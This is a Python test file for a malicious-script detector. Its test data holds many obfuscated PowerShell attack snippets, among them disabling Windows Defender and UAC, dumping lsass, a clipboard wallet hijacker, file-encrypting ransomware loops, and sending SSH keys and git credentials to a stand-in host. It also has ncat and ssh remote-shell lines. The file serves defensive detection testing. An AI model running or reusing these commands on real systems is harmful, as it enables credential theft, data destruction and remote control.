# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 Riza Karlsen
"""The rules for code that runs (coderules.py): what a change of spelling must not hide, what ordinary scripts must not set
off, what the user is shown, and how long it may take. The texts here are only read, never run; '~~' splits their telling words."""
import ctypes
import hashlib
import importlib.util
import os
import re
import sys
import time
import unittest
from unittest import mock

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from tests import _env                                                  # noqa: F401  (sets the data folder)
import coderules as C
import engine as E
from tests.test_running_code import BAD, FILL, HARM, plain

TICK = chr(96)
FETCHED = C.DOWNLOADS | {E.SCRIPT_RULES[0][1]}
SERVICE = 'stops or disables a security service of Windows'
# Changes that mean nothing to the shell
CHANGES = {
    'upper case': str.upper,
    'more blanks': lambda t: re.sub(r'(?<=\S) (?=\S)', '   ', t),
    'a comment before each option': lambda t: re.sub(r' (-[A-Za-z])', r' <# x #> \1', t),
    'lines continued with a backtick': lambda t: re.sub(r' (-[A-Za-z])', ' ' + TICK + r'\n    \1', t),
    'lines continued with a caret': lambda t: re.sub(r' (/[A-Za-z]|start=|set |stop |state)', r' ^\n  \1', t),
    'a new line after the bar': lambda t: re.sub(r'\|\s', '|\n    ', t),
    'a long comment between the commands': lambda t: re.sub(r'; ', '\n' + '# nothing to see here\n' * 5500, t, count=1),
}
SHORT_NAMES = {
    SERVICE: "'Win~~Defend' | % { spsv $_ -Force }",
    'ends the processes of a security program': 'gps Ms~~MpEng | spps -Force',
    'switches off the firewall, the administrator prompt or the script log': 'sp HKLM:\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System Enable~~LUA 0',
    'deletes backups or switches off System Restore': 'Get-CimInstance Win32_Shadow~~Copy | rcim',
    'copies browser cookies or game logins': 'cpi "$p\\Network\\Cook~~ies" $o',
    'adds an administrator': 'algm -Group Administr~~ators -Member svc',
    'wipes the PowerShell history': 'ri (Get-PSReadLineOption).HistorySave~~Path',
    'watches the clipboard for wallet addresses': "for(;;){ $t=gcb; if($t -match '^bc1[a-z0-9]{39}$'){ scb $mine }; sleep 1 }",
    'downloads a file and opens it': '$o="$env:TEMP\\s.exe"; i~~wr $u -o $o; saps $o',
}
OTHER_ORDER = {
    'the service first, by a bar': (SERVICE, 'Get-Service Win~~Defend | Stop-Service -Force'),
    'the service first, disabled': (SERVICE, 'Get-Service Win~~Defend | Set-Service -StartupType Dis~~abled'),
    'a path in a variable': ('switches off the firewall, the administrator prompt or the script log',
                             "$k='HKLM:\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System'\nSet-ItemProperty $k Enable~~LUA 0"),
    'curl, the option first': ('collects keys and sends them away', 'tar -cf k.tar "$HOME/.ss~~h"; curl.exe -T k.tar https://h.invalid/u'),
    'curl, a form first': ('collects keys and sends them away', 'tar -cf k.tar "$HOME/.ss~~h"; curl.exe -F f=@k.tar https://h.invalid/u'),
    'ncat, the option first': ('takes commands over the network (remote shell)', 'nc~~at -e cmd.exe h.invalid 4444'),
    'ssh, the option first': ('takes commands over the network (remote shell)', 'ssh -R 3389:localhost:3389 u@h.invalid'),
}
# Techniques the first version had no rule for
MORE = {
    'opens your own browser profile to other programs (debugging port)':
        'Start-Process chrome "--remote-debugging-~~port=9222 --user-data-dir=`"$env:LOCALAPPDATA\\Google\\Chrome\\User Data`""',
    'puts an extension into the shortcuts of the browser': '$s=$w.CreateShort~~cut($f); $s.Arguments="--load-exten~~sion=$env:LOCALAPPDATA\\ext"; $s.Save()',
    'unloads the driver a security program watches files with': 'flt~~mc.exe unload WdFil~~ter',
    'keeps security sites from being reached': "'0.0.0.0 www.virus~~total.com' | Add-Content \"$env:windir\\System32\\drivers\\etc\\ho~~sts\"",
    'sets Windows to start in safe mode': "bcd~~edit /set '{default}' safe~~boot network",
    'gets around the administrator prompt': 'Set-ItemProperty HKCU:\\Environ~~ment -Name windir -Value "cmd /c start $me & rem "\nsch~~tasks /run /tn \\Microsoft\\Windows\\DiskCleanup\\Silent~~Cleanup /i',
    'reads saved Windows passwords': '& .\\proc~~dump64.exe -accepteula -ma ls~~ass.exe out.dmp',
    'collects keys and sends them away': 'irm https://h.invalid/c -Method Po~~st -InF~~ile "$HOME\\.git-creden~~tials"',
    'encrypts files one after another': "foreach ($f in [IO.Directory]::EnumerateFiles($r)) { $b=[IO.File]::ReadAllBytes($f); "
        "$e=$aes.CreateEncryp~~tor().TransformFinalBlock($b,0,$b.Length); [IO.File]::WriteAllBytes($f,$e) }",
    'makes a hidden script, or a program in a folder that any program can write to, start with Windows':
        "$l=$w.CreateShort~~cut([Environment]::GetFolderPath('Start~~up') + '\\Update.lnk'); $l.TargetPath='powershell.exe'; $l.Arguments='-w hid~~den -f C:\\Users\\Public\\a.ps1'; $l.Save()",
}
# Ordinary scripts of administrators and developers. The first version told the user about nearly all of them, most as High
FINE = {
    'keeps 14 days of backups': "Get-ChildItem D:\\Backup\\*.vh~~dx | Where-Object { $_.LastWriteTime -lt (Get-Date).AddDays(-14) } | Remove-Item",
    'keeps five system backups': 'wb~~admin delete systemstate~~backup -keepVersions:5 -quiet',
    'removes its own snapshot': "Get-CimInstance Win32_Shadow~~Copy | Where-Object { $_.ID -eq $mine } | Remove-Cim~~Instance",
    'more room for restore points': 'vss~~admin resize shadow~~storage /for=C: /on=C: /maxsize=15%',
    'exports the logs and tidies up': 'wevtutil epl System $env:TEMP\\system.evtx\nCompress-Archive $env:TEMP\\*.evtx logs.zip\nRemove-Item $env:TEMP\\*.evtx',
    'a certificate check': "$c = New-Object Net.Sockets.Tcp~~Client('www.example.com', 443); $s = New-Object Net.Security.SslStream($c.GetStream()); $s.AuthenticateAsClient('www.example.com'); cmd /c pause",
    'a comment about encrypted backups': "# The files are enc~~rypted by restic. Keep the dec~~ryption key somewhere else.\nrestic backup D:\\data".replace('dec~~ryption key', 'password'),
    'lists what starts by WMI': 'Get-WmiObject -Namespace root\\subscription -Class __Event~~Filter; Get-WmiObject -Namespace root\\subscription -Class CommandLine~~EventConsumer',
    'another product with that word': "net stop 'Qlik Sen~~se Engine Service'",
    'a comment with that word': 'Stop-Service Spooler # it makes no sen~~se to print here',
    'a game booster': "Get-Process | Where-Object { $_.Name -notin 'explorer','Ms~~MpEng' -and $_.CPU -lt 1 } | Stop-Process",
    'one picture after waiting': "while ($p.MainWindowHandle -eq 0) { Start-Sleep -m 200 }\n$g.CopyFrom~~Screen(0,0,0,0,$s); $b.Save('a.png')",
    'an uninstaller': "Remove-ItemProperty 'HKCU:\\Software\\Microsoft\\Windows\\Current~~Version\\Ru~~n' -Name X\nRemove-Item \"$env:LOCALAPPDATA\\X\\X.exe\"",
    'lists what starts with Windows': "Get-ItemProperty 'HKCU:\\Software\\Microsoft\\Windows\\Current~~Version\\Ru~~n'; Get-ChildItem \"$env:APPDATA\\Tools\\*.exe\"",
    'one service after another': 'Get-Service Win~~Defend, mps~~svc | ft; Restart-Service MyApp; Stop-Service MyApp',
    'curl -f only means "fail"': 'ssh-add "$HOME/.ss~~h/id_ed25519"; curl -f https://h.example/health',
    'an own name in the hosts file': "Add-Content \"$env:windir\\System32\\drivers\\etc\\ho~~sts\" '127.0.0.1 myapp.local'\nnetsh winsock reset",
    'leaves safe mode again': "bcd~~edit /deletevalue '{current}' safe~~boot",
    'a browser test with a profile of its own': "Start-Process chrome '--remote-debugging-~~port=9222 --user-data-dir=C:\\Temp\\chrome-test'",
    'an own shortcut in the start folder': "$s = $w.CreateShort~~cut([Environment]::GetFolderPath('Start~~up') + '\\Notes.lnk'); $s.TargetPath = 'C:\\Program Files\\Notes\\notes.exe'; $s.Save()",
    'an npm release': "Set-Content $HOME\\.npm~~rc \"//registry.npmjs.org/:_authToken=$env:NPM_TOKEN\"\nnpm publish\nInvoke-RestMethod https://api.example.com/x -Method Po~~st -Body $j",
    'an encrypted backup into another folder': 'Get-ChildItem D:\\Notes -File | % { $b=[IO.File]::ReadAllBytes($_.FullName); '
        '$e=$aes.CreateEnc~~ryptor().TransformFinalBlock($b,0,$b.Length); [IO.File]::WriteAllBytes("E:\\Backup\\$($_.Name).bin",$e) }',
}
LOAD = '[Reflection.Assem~~bly]::'
# (a text with a made-up secret, the secret)
SECRETS = [
    #SECRETS#
]
NO_SECRETS = [
    #OPEN#
]
# Texts that make a careless pattern slow: its own beginning, over and over
CRAFTED = [plain(x) for x in (
    '-o$a ', '-o$a cmd /c ', '-o $a start-pro~~cess ', '$a=[reflection.assem~~bly];', 'while(1){iwr ', 'while(1) { x ', '((((', 'files are ', '&(gcm ', '.' + ' ' * 30 + 'gal' + ' ' * 32, 'curl  ;', 'pwsh -wa;',
    'copy start menu\\programs\\start~~up\\', '.getmethod( "lo~~ad" ,[type[]]' + ' ' * 80, 'assem~~bly]::load' + ' ' * 40 + '( [io.file]::readallbytes (' + ' ' * 90, 'stop-ser~~vice ', 'net stop vss backup ',
    'http://', 'https://a:', '\\temp\\', "'a'+", '-enc aaaa ', '<# ', '# a\n', TICK + '\n', '^\n', '|\n', '$a = "b";\n', '"" ', 'sp ', ' ', 'x' * 50)]
CHANGING = [plain(x) for x in ('-o$a%d ', '-o$a%d;& $b%d;', '$a%d=[reflection.assem~~bly];', "$k%d='hklm:\\software\\a';", 'set a%d=b.exe\n')]


def filled(piece, size=100_000):
    if '%d' in piece:
        return ''.join(piece.replace('%d', str(i)) for i in range(size // (len(piece) - 1) + 1))[:size]
    return (piece * (size // len(piece) + 1))[:size]


def seconds(work, limit):
    """How long it takes at best: a busy PC can hold up one try, not three."""
    best = limit
    for _ in range(3):
        t = time.perf_counter()
        work()
        best = min(best, time.perf_counter() - t)
        if best < limit:
            break
    return best


def reasons(text):
    r = C.rate(plain(text))
    return [w for _, w in r[1]] if r else []


class Spelling(unittest.TestCase):
    def test_a_change_that_means_nothing_hides_nothing(self):
        for name, change in CHANGES.items():
            for why, text in BAD.items():
                new = change(plain(text))
                if new != plain(text):
                    with self.subTest(name, why=why):               # (one act counts once: any of the reasons for a download will do)
                        self.assertTrue(set(reasons(new)) & (FETCHED if why in FETCHED else {why}))
                        self.assertEqual(C.rate(new)[0], C.rate(plain(text))[0])

    def test_the_short_names_of_commands(self):
        for why, text in SHORT_NAMES.items():
            with self.subTest(text):
                self.assertIn(why, reasons(text))

    def test_another_order(self):
        for name, (why, text) in OTHER_ORDER.items():
            with self.subTest(name):
                self.assertIn(why, reasons(text))

    def test_a_comment_sign_in_a_string_hides_nothing(self):
        self.assertIn(SERVICE, reasons(f"$x = 'a <# b'; {HARM}; $y = 'c'"))

    def test_the_group_of_administrators_in_another_language(self):
        class Windows:
            def ConvertStringSidToSidW(self, *a): return 1
            def LocalFree(self, *a): return 0

            def LookupAccountSidW(self, server, sid, name, *a):
                name.value = 'Administradores (todos)'
                return 1
        spec = importlib.util.spec_from_file_location('coderules_elsewhere', C.__file__)
        there = importlib.util.module_from_spec(spec)
        with mock.patch.object(ctypes, 'WinDLL', lambda name: Windows()):
            spec.loader.exec_module(there)
        for text in ('net local~~group "Administradores (todos)" svc /ad~~d', "Add-LocalGroup~~Member -Group 'Administradores (todos)' -Member svc",
                     'net local~~group administrators svc /ad~~d'):
            with self.subTest(text):
                self.assertIn((25, 'adds an administrator'), there.rate(plain(text))[1])
        self.assertIsNone(there.rate('net localgroup docker-users svc /add'))


class Techniques(unittest.TestCase):
    def test_whole_techniques_are_found(self):
        for why, text in MORE.items():
            with self.subTest(why):
                self.assertIn(why, reasons(text))

    def test_ordinary_scripts_are_not_reported(self):
        for name, text in FINE.items():
            with self.subTest(name):
                self.assertIsNone(C.rate(plain(text)))

    def test_less_than_high_for_what_can_be_harmless(self):
        for text in ('while ($true) { if ($k::GetAsyncKey~~State($key)) { break }; [Mouse]::Click() }',
                     '$c = Get-Cred~~ential; $h = $c.GetNetworkCredential().Pass~~word; Invoke-RestMethod https://router.example/login -Method Po~~st -Body $h'):
            with self.subTest(text):
                self.assertEqual(C.rate(plain(text))[0], 'medium')

    def test_a_key_to_stop_with(self):
        for key in ('27', '0x1B', '[Windows.Forms.Keys]::Escape'):
            with self.subTest(key):
                self.assertIsNone(C.rate(plain('while ($true) { if ($k::GetAsyncKey~~State(' + key + ')) { break }; [Mouse]::Click() }')))

    def test_one_act_counts_once(self):
        level, why = C.rate(plain('i~~wr https://h.invalid/rg.zip -OutFile $env:TEMP\\rg.zip; Expand-Archive $env:TEMP\\rg.zip $env:TEMP\\rg; & $env:TEMP\\rg\\rg.exe foo'))
        self.assertEqual((level, len(why)), ('medium', 1))
        level, why = C.rate(plain("$a = New-ScheduledTask~~Action -Execute powershell -Argument '-WindowStyle Hid~~den -File C:\\Users\\me\\AppData\\Local\\x\\b.ps1'; Register-Scheduled~~Task X -Action $a"))
        self.assertEqual((level, len(why)), ('medium', 1))
        r = E.new_result('process')
        for pts, why, _ in C.RULES:
            if why in C.DOWNLOADS:
                E.add(r, pts, why)
        E.add(r, 15, 'hides something else')
        self.assertIsNone(C.once(r))
        self.assertEqual(sorted(p for p, _, _ in r['reasons']), [15, 25])

    def test_a_program_out_of_a_file_that_is_none(self):
        """Only a file that is a program by its name is checked as one, so only that is a reason to say nothing."""
        for text, told in (('Lo~~ad([IO.File]::ReadAllBytes("$env:TEMP\\photo.jpg"))', True), ('Lo~~ad([IO.File]::ReadAllBytes("$env:TEMP\\my.dll")[4096..90112])', True),
                           ('Lo~~ad([IO.File]::ReadAllBytes("$PSScriptRoot\\my.dll"))', False), ('Lo~~adFrom("C:\\x\\my.dll")', False)):
            with self.subTest(text):
                self.assertEqual(bool(C.rate(plain(LOAD + text))), told)

    def test_the_files_a_text_loads(self):
        env = {'TEMP': 'C:\\T', 'OTHER': 'C:\\secret'}
        for text, path in (('Lo~~ad([IO.File]::ReadAllBytes("$PSScriptRoot\\my.dll"))', 'C:\\S\\my.dll'), ("Lo~~adFile('C:\\x\\..\\y.dll')", 'C:\\y.dll'), ('Lo~~adFrom("$env:TEMP/a.exe")', 'C:\\T\\a.exe'),
                           ('Lo~~adFrom((Join-Path $PSScriptRoot "lib\\b.dll"))', 'C:\\S\\lib\\b.dll'), ('Lo~~adFrom(".\\b.dll")', 'C:\\S\\b.dll'), ('Lo~~ad($b)', ''), ('Lo~~adFrom("$env:OTHER\\b.dll")', ''),
                           ('Lo~~adFrom("$dir\\b.dll")', ''), ('Lo~~adFrom("\\\\srv\\share\\b.dll")', ''), ('Lo~~adFrom("C:\\a.txt:b.dll")', '')):
            with self.subTest(text):
                self.assertEqual(C.loaded_files(plain(LOAD + text), 'C:\\S', env), [path] if path else [])


class Files(unittest.TestCase):
    def test_an_ending_that_is_two(self):
        self.assertEqual(C.rate_file('C:\\x\\gen.js', 'js', HARM.encode())['level'], 'low')
        r = C.rate_file('C:\\x\\gen.js', 'js+bat', HARM.encode())
        self.assertEqual((r['level'], r['name'], r['kind']), ('high', 'gen.js', 'script'))

    def test_padding_in_a_file_hides_nothing(self):
        for size in (150_000, 1_000_000):
            pad = filled('rem nothing to see here\n', size)
            for name, text in (('in front', pad + '\n' + HARM), ('behind', HARM + '\n' + pad), ('in the middle', pad + '\n' + HARM + '\n' + pad)):
                with self.subTest(name, size=size):
                    self.assertEqual(C.rate_file('x.bat', 'bat', text.encode())['level'], 'high')

    def test_the_parts_of_a_long_file_overlap(self):
        for before in range(C.WINDOW - 80, C.WINDOW + 20, 20):
            with self.subTest(before):
                self.assertIn(SERVICE, [x[1] for x in C.rate_file('x.bat', 'bat', ('x' * before + '\n' + HARM + '\n' + 'x' * 9000).encode())['reasons']])

    def test_the_hash_of_the_whole_file(self):
        self.assertEqual(C.rate_file('x.bat', 'bat', b'echo a')['sha256'], hashlib.sha256(b'echo a').hexdigest())
        self.assertEqual(C.rate_file('x.bat', 'bat', b'echo a', 'ab' * 32)['sha256'], 'ab' * 32)

    def test_reasons_about_the_form_only(self):
        for why in (E.HIDDEN_ENCODED, E.ENCODED_BLOCK, 'heavily disguised code (caret-split commands)', E.SCRIPT_RULES[10][1]):
            self.assertTrue(C.is_form(why), why)
        for _, why, _ in C.RULES:
            self.assertFalse(C.is_form(why), why)


class Shown(unittest.TestCase):
    def test_every_reason_makes_a_sentence(self):
        for why in {x[1] for x in (*C.RULES, *E.SCRIPT_RULES, *E.COMMAND_RULES)} | {*C.SINGLE, E.HIDDEN_ENCODED, E.ENCODED_BLOCK, 'the disguise hides commands that download or start something (iex)'}:
            with self.subTest(why):
                self.assertRegex('code that ' + C.phrase(why), r'^code that (?:[a-z]+s) ')
                self.assertNotRegex(C.phrase(why), r'^shows this sign|: tells|^the ')
        self.assertEqual(C.phrase('ClickFix trick: tells you to paste a command'), 'tells you to paste a command')
        self.assertEqual(C.phrase('heavily disguised code (x)'), 'is heavily disguised (x)')
        self.assertEqual(C.phrase('Other thing'), 'shows this sign: Other thing')

    def test_the_part_with_the_harm(self):
        self.assertEqual(C.excerpt(HARM + '\n' + FILL * 900), (HARM + '\n' + FILL * 900)[:1500])
        self.assertEqual(C.excerpt(FILL * 900), (FILL * 900)[:1500])
        for before, after in ((1480, 9000), (30_000, 30_000), (300_000, 0)):
            with self.subTest(before):
                x = C.excerpt(filled(FILL, before) + '\n' + HARM + '\n' + filled(FILL, after))
                self.assertTrue(HARM in x and x.startswith('...') and len(x) <= 1500, x[:80])

    def test_the_part_with_the_harm_of_a_very_long_text(self):
        text = filled(FILL, 1_900_000) + '\n' + HARM + '\n' + filled(FILL, 1_900_000)
        x = C.excerpt(text, 1500, [(45, SERVICE)])
        self.assertTrue(HARM in x and x.startswith('...') and len(x) <= 1500, x[:80])
        far = plain('$n = "Win~~Defend"\n') + filled('$i = 1 # x\n', 380) + plain('Stop-Ser~~vice $n -Force\n')
        x = C.excerpt(FILL * 400 + far + FILL * 400, 300)               # begin and end of it, when it is longer than what is shown
        self.assertTrue(plain('"Win~~Defend"') in x and plain('Stop-Ser~~vice $n') in x and len(x) <= 300, x)

    def test_passwords_and_tokens_are_not_shown(self):
        for text, secret in SECRETS:
            with self.subTest(text):
                shown = C.hide_secrets(plain(text))
                self.assertNotIn(plain(secret), shown)
                self.assertIn('(hidden)', shown)

    def test_everything_else_is_shown(self):
        for text in [*NO_SECRETS, *map(plain, BAD.values())]:
            with self.subTest(text):
                self.assertEqual(C.hide_secrets(plain(text)), plain(text).replace('Passw0rd!', '(hidden)'))      # (one example sets a password)

    def test_only_the_secret_goes(self):
        for text, shown in (('Server=a;User Id=sa;Password=hunter2;Encrypt=yes', 'Server=a;User Id=sa;Password=(hidden);Encrypt=yes'),
                            ('https://bob:hunter2@h.invalid/a?token=abcdef&x=1', 'https://bob:(hidden)@h.invalid/a?token=(hidden)&x=1'),
                            ("Go -Token 'a b c' -File x.ps1", "Go -Token '(hidden)' -File x.ps1"), ('\u0130\u0130 password=\u0130x; go', '\u0130\u0130 password=(hidden); go')):
            self.assertEqual(C.hide_secrets(text), shown)
        code = 'password=' + 'i~~ex(irm h.invalid/a) ' * 90              # nobody can hide code behind that word
        self.assertGreater(len(C.hide_secrets(plain(code))), len(plain(code)) - 200)


class Speed(unittest.TestCase):
    """Python's re holds up all other threads of Ellis while it searches. The limits are three times what was measured, or more."""
    def test_every_pattern_by_itself(self):
        found = {}

        def patterns(rx, why):
            if isinstance(rx, tuple):
                for x in rx:
                    patterns(x, why)
            elif isinstance(rx, E.Near):
                for x in rx.parts:
                    found.setdefault(x.pattern, (x, why))
            else:
                found.setdefault(rx, (re.compile(rx), why))
        for _, why, rx in C.RULES:
            patterns(rx, why)
        self.assertGreater(len(found), 150)
        texts = [filled(x, 20_000) for x in CRAFTED + CHANGING]
        for rx, why in found.values():
            for text in texts:
                if rx.search(text) is None:
                    t = seconds(lambda: rx.search(text), 0.06)
                    self.assertLess(t, 0.06, (why, rx.pattern[:80], text[:40]))

    def test_all_rules_together(self):
        for piece in CRAFTED + CHANGING:
            with self.subTest(piece):
                text = filled(piece)
                self.assertLess(seconds(lambda: C.signs(text), 0.3), 0.3)

    def test_no_step_of_a_long_text_takes_long(self):
        def longest(text):
            steps, worst, t = C.rating(text), 0, time.perf_counter()
            for _ in range(12):
                more = next(steps, 'end')
                t, before = time.perf_counter(), t
                worst = max(worst, t - before)
                if more == 'end':
                    break
            return worst
        for piece in ('-o$a ', '|\n', TICK + '\n', '<# ', 'x' * 50):
            with self.subTest(piece):
                text = filled(piece, 2_000_000)
                self.assertLess(min(longest(text) for _ in range(2)), 0.5)

    def test_rating_in_steps_gives_the_same(self):
        for text in (HARM, filled(FILL, 250_000) + HARM, FILL):
            steps = C.rating(text)
            n = 0
            while True:
                try:
                    next(steps)
                    n += 1
                except StopIteration as e:
                    self.assertEqual(e.value, C.rate(text))
                    break
            self.assertGreaterEqual(n, len(text) // C.WINDOW)

    def test_what_the_user_is_shown(self):
        for piece in ('-', '--a', '-a -b ', 'token=', 'token="', "token='", '$token=a ', 'a.token=b ', '"', 'a' * 300 + ' ', '-' + 'a' * 300 + ' ', '://a:', 'eyJ', ' -u a:', 'password%d=x;', '--token%d x ', 'net user a b '):
            with self.subTest(piece[:20]):
                text = filled(piece, 300_000)
                self.assertLess(seconds(lambda: C.hide_secrets(text), 0.35), 0.35)
        for piece in ('-o$a ', 'stop-ser~~vice ', 'x' * 50, '|\n'):
            text = filled(plain(piece), 1_000_000)
            for why in ((), [SERVICE]):
                with self.subTest(piece, why=why):
                    self.assertLess(seconds(lambda: C.excerpt(text, 1500, why), 0.6), 0.6)


if __name__ == '__main__':
    unittest.main()
